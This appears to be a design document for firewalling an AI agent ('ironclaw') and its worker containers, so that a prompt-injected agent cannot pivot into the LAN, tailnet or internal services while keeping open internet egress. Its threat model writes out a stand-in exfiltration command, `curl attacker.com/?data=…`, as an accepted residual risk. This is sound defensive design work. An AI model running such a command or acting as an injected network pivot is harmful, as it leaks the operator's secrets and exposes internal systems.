# Network Isolation + Autonomous Containment — Design

**Date:** 2026-07-15 (revised — pivoted from domain-allowlist to one-way network isolation)
**Branch:** `feat/inbound-slack-voice`
**Status:** Design — approved shape, pending spec review
**Addresses:** security-audit items **H3** (unrestricted egress) and **H1** (sandbox-off host code-exec), autonomous half.

## 0. Revision note

An earlier version of this design proposed a deny-by-default **domain allow-list proxy**. That was the wrong target. The operator's requirement: **the agent needs open outbound internet for research/knowledge — any URL — but nothing should be able to reach *into* the internal network, and nothing external should reach *in*.** One-way: out to the internet, never into the LAN/tailnet/services. This revision replaces the allow-list proxy with a **network-scope firewall** (allow internet + loopback + the few needed internal paths; block the rest of the private network). The proxy module (`src/sandbox/proxy/`) is now dead code to be retired.

## 1. Problem

The agent and its workers have **unrestricted network access in both directions relative to the internal network**:
- **Host processes** (the ironclaw agent, all 6 stdio MCP servers incl. playwright, builtin `http`/`web_fetch`) run as uid `ironclaw` and can reach the LAN (`192.168.1.0/24`), the tailnet (`100.64.0.0/10`), pg, and sibling containers — not just the internet.
- **Worker containers** (`ironclaw-jobs`) attach to a non-internal bridge with full outbound and can reach siblings/host services (partially mitigated: pg was moved to `ironclaw-data`).

This makes the agent a **pivot point**: a prompt-injected agent could scan/reach LAN devices, tailnet peers, or internal services. That lateral reach — not internet access — is the exposure the operator cares about.

## 2. Goal

- **Open internet egress** for the agent and its tools (research/knowledge — any URL). Playwright, `http`/`web_fetch`, worker `curl`/`cargo`/`pip` all reach the internet freely.
- **No reach into the internal network:** the agent (host + workers) cannot initiate connections to the LAN, the tailnet, pg (except the paths that legitimately need it), or sibling containers.
- **No inbound:** nothing external reaches into the agent/network (already largely true — services are tailnet/loopback-bound, no funnel/tunnel; keep it that way).
- **Localhost tools keep working:** Ollama (`127.0.0.1:11434`), pg (`127.0.0.1:5432`), and every loopback service stay reachable from the host agent. Stdio MCP servers (pipe transport) are unaffected.

## 3. Threat model

Indirect prompt injection turning the agent into a network pivot. The agent must not be able to initiate connections into the internal network (LAN/tailnet/siblings/services). Inbound stays closed.

**Accepted residual (operator-confirmed):** open internet egress leaves an **internet-exfil path** (`curl attacker.com/?data=…`). This is consciously accepted in exchange for research utility, and mitigated at the **read layer**: the C1/SHEL fixes block autonomous file/secret reads, and there is no `secret_get` tool — so an injected *autonomous* agent cannot easily obtain secrets to exfil. Interactive host reads remain possible (Phase 3 / operator present).

Out of scope: malicious operator; kernel/hypervisor escape; supply-chain compromise of a reached internet host.

## 4. Mechanism decision — firewall, not proxy

Enforce one-way isolation with a **kernel firewall**, applied at two layers, with a single consistent policy (*allow internet + loopback + explicitly-needed internal paths; drop the rest of the private ranges*):

- **Host processes** → `nftables` owner-match on the `output` chain for uid `ironclaw`.
- **Worker containers** → the `DOCKER-USER` chain (evaluated before Docker's own accept rules) matching the `ironclaw-jobs` subnet.

This **replaces** the domain allow-list proxy entirely. `src/sandbox/proxy/`, `SandboxManager`, and `ContainerRunner` become dead code (retired in §9). No new Rust tools; the control is host configuration, reversible and testable independent of the binary.

Private ranges to drop (destinations): `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16` (link-local/IMDS), `100.64.0.0/10` (tailnet), and the tailnet IPv6 `fd7a:115c:a1e0::/48` + `fc00::/7` ULA + `fe80::/10`. Internet destinations (public IPs) are allowed by falling through.

## 5. Architecture

### 5.1 Host firewall (uid `ironclaw`)
`nftables` inet table, `output` hook, matching `meta skuid ironclaw`:
- **ACCEPT** loopback (`oif lo`, dest `127.0.0.0/8` + `::1`) — Ollama, pg, neo4j, voice, CUPS, the `127.0.0.53` DNS stub. **Keeps all localhost tools working.**
- **ACCEPT** established/related.
- **ACCEPT** the specific internal paths the agent legitimately needs (enumerate + pin): none beyond loopback are currently required for the host agent — pg and Ollama are loopback; the orchestrator is in-process. (If a tool later needs a specific LAN/tailnet host, add a single `daddr <ip> accept` above the drop.)
- **DROP** the private ranges in §4 (this is the "no reach into the network" rule).
- **ACCEPT** everything else (public internet) — research/knowledge.
- **All MCP servers get open internet.** Because `playwright`, `trek`, `worldmonitor`, `vibe-trading`, `msb`, and `ocr` all run as uid-`ironclaw` children, they fall under this rule and reach the internet freely (trek's transit/data APIs, worldmonitor's feeds, playwright browsing, etc.). No per-server carve-out is needed — the model is *allow internet, block internal*, so any server hitting public APIs just works. The only thing they cannot do is reach *into* the LAN/tailnet/pg.
- DNS note: the agent queries `127.0.0.53` (loopback → accepted). Upstream forwarding to `192.168.1.1`/`100.100.100.100` is done by `systemd-resolved` under a *different* uid, so the `ironclaw` drop does not affect it. No special DNS rule needed on the host.

### 5.2 Worker firewall (`DOCKER-USER`, `ironclaw-jobs` subnet `172.21.0.0/16`)
Workers keep a **non-internal** bridge (internet via NAT), with `DOCKER-USER` rules on `saddr 172.21.0.0/16`:
- **ACCEPT** → the orchestrator only (`172.21.0.1:<orchestrator_port>`) — the one internal path workers need (LLM proxy + job coordination).
- **DROP** → all other private ranges in §4 (pg, siblings, LAN, tailnet, host services).
- **ACCEPT** → public internet (fall-through).
- **DNS:** set workers' DNS to a **public resolver** (`--dns 1.1.1.1` / `--dns 8.8.8.8` in `ContainerJobConfig`), so container name resolution rides the allowed internet path rather than the host's LAN/tailnet forwarders. (`ironclaw-data` pg network is separate; workers are not attached to it.)

### 5.3 Loopback services preserved
No change to how the agent reaches Ollama/pg/localhost tools — all loopback, all accepted (§5.1). Stdio MCP servers use pipes (no network), unaffected. This is the direct answer to "will localhost tools still work": **yes.**

### 5.4 No allow-list, no egress tools
The domain allow-list, seed list, deny-log, `egress_log`, and `egress_allow_domain` are **removed from scope** — there is no list to curate when internet is open. (A lightweight *connection log* of blocked-internal attempts is an optional future add for visibility; not built now.)

### 5.5 Reversibility & fail-safe
The firewall is applied via an idempotent, snapshotted script (systemd-managed ruleset). Bring-up: snapshot current ruleset → apply → smoke-test (agent LLM call, an internet fetch, pg, a *blocked* LAN probe) → auto-rollback on any smoke failure. A dedicated management allowance ensures the operator is never locked out (SSH/tailnet management paths are inbound, not uid-`ironclaw` output, so unaffected — but verified explicitly).

## 6. Phasing

### Phase 1 — Network isolation firewall
1. Author the host `nftables` ruleset (uid `ironclaw` output policy, §5.1) + the `DOCKER-USER` worker rules (§5.2), idempotent, systemd-loaded, snapshot/rollback wrapper.
2. Set worker DNS to a public resolver in `ContainerJobConfig` (code, TDD — the only source change in Phase 1).
3. Smoke matrix: host agent reaches internet ✓ + Ollama/pg ✓ + LAN probe blocked ✓ + tailnet probe blocked ✓; a manually-run worker reaches internet ✓ + orchestrator ✓ + pg blocked ✓ + LAN blocked ✓.
**Exit:** one-way isolation verified live; no localhost/DNS regressions.

### Phase 2 — Activate autonomous containment (H1 autonomous half)
1. Flip `agent.autonomous_sandbox=true`; autonomous jobs run in the hardened worker (contained FS/exec) **and** network-isolated by Phase 1.
2. Smoke: job → worker → completion; containment probe (`rm -rf` can't reach host FS/master-key/socket); network probe (worker can't reach pg/LAN/tailnet, can reach internet + orchestrator).
**Exit:** autonomous jobs do real, contained, network-isolated work; `H9` reaper confirmed active.

### Phase 3 — Interactive fs/exec containment (H1 interactive half) — **DEFERRED**
Route the six side-effecting tools through the worker for interactive turns; fix the `app.rs` registration gate. (Interactive *network* isolation is already covered by Phase 1's host firewall — an interactive shell also runs as uid `ironclaw` and is blocked from internal.)

## 7. Error handling & fail-safe
- **Firewall bring-up:** snapshot → apply → smoke → auto-rollback; never leave a half-applied ruleset. Idempotent (re-applies cleanly).
- **Lockout guard:** verify inbound management (SSH `:22`/`:2222`, tailnet gateway) is unaffected before persisting.
- **Worker DNS:** if the public resolver is unreachable, workers fail name resolution loudly (fail-closed for that job), not silently fall back to LAN.

## 8. Testing
- **Code (TDD):** `ContainerJobConfig` public-DNS injection — unit test asserts `--dns` set; caller-level test that the container create spec carries it.
- **Firewall (integration/manual, Docker + host):** the §6 smoke matrices as scripted assertions; a container on `172.21.0.0/16` proving internet-yes / orchestrator-yes / pg-no / LAN-no; host uid-`ironclaw` proving internet-yes / loopback-yes / LAN-no / tailnet-no.
- **Phase 2:** job → worker → completion + containment + network probes.

## 9. Retirement / cleanup (dead code)
This model makes the entire proxy/sandbox-manager stack dead:
- Delete `src/sandbox/proxy/` (whole module), `src/sandbox/manager.rs`, `src/sandbox/container.rs`.
- Remove the `ShellTool::with_sandbox` / `execute_sandboxed` seam (host shell uses `execute_direct`; network is governed by the firewall now).
- Keep `src/sandbox/config.rs` only if still referenced (else delete); keep the orchestrator worker path.
- Grep-guided (only delete provably-unused); update `CLAUDE.md` + `src/tools/README.md`.

## 10. Related finding (separate item, not this plan)
**LAN-exposed inbound listeners** — `worldmonitor` `0.0.0.0:3300`, `trek` `0.0.0.0:3100`, plus `:3000`/`:5001`/`:2222`. These are the *inbound* half of "nothing reaches back in" — reachable from the LAN. Rebind to loopback/tailnet or firewall inbound. **This is independent of their outbound internet access** — e.g. trek keeps full internet egress (§5.1); only its inbound `:3100` LAN listener is the exposure. Tracked separately from the agent-egress work.

## 11. Out of scope
- Interactive fs/exec containment (Phase 3).
- Internet-exfil prevention (consciously accepted residual, §3).
- The LAN-inbound listeners (§10 — separate item).
- H5 (master-key placement), H8 (off-host backup).

## 12. Risks
- **Over-broad drop breaks a legit path.** Mitigate: enumerate needed internal paths (currently just loopback for host, orchestrator for workers), snapshot/smoke/rollback bring-up, add narrow `daddr` exceptions if a real need surfaces.
- **Worker DNS.** Public resolver required (§5.2); verified in smoke.
- **`172.16.0.0/12` blanket drop vs docker.** Workers need `172.21.0.1` (orchestrator) — explicitly accepted above the drop; the drop covers other `172.x`. Host agent doesn't reach docker subnets directly (loopback published ports), so the host drop is safe — verified in smoke.
- **nftables vs existing rules.** Docker manages its own iptables; use `DOCKER-USER` (Docker-sanctioned) for worker rules and a separate `inet` table for the host owner-match to avoid clobbering Docker's chains.

## Phase 1 validation (2026-07-15)
Host owner-match spike run live (temporary `inet ironclaw_egress_test`, uid `ironclaw`=**994**, auto-removed):
- internet `200`, DNS `OK`, Ollama loopback `200`, pg loopback `REACHABLE` — **open internet + localhost intact**.
- LAN router (`192.168.1.1`) `000`/BLOCKED, tailnet MagicDNS (`100.100.100.100`) `000`/BLOCKED — **internal blocked**.
- Live agent unaffected during the spike: gateway `200`, deep-health `db:ok llm:ok`.
- Baseline confirmed: existing tables are Docker's `ip*` iptables-nft; the host rule's separate `inet` table does not clobber them.
**Conclusion:** the §5.1 host policy is correct as written (uid 994, allow lo+established+internet, drop private). Proceed to persist (Task 3) + worker rules (Task 4).
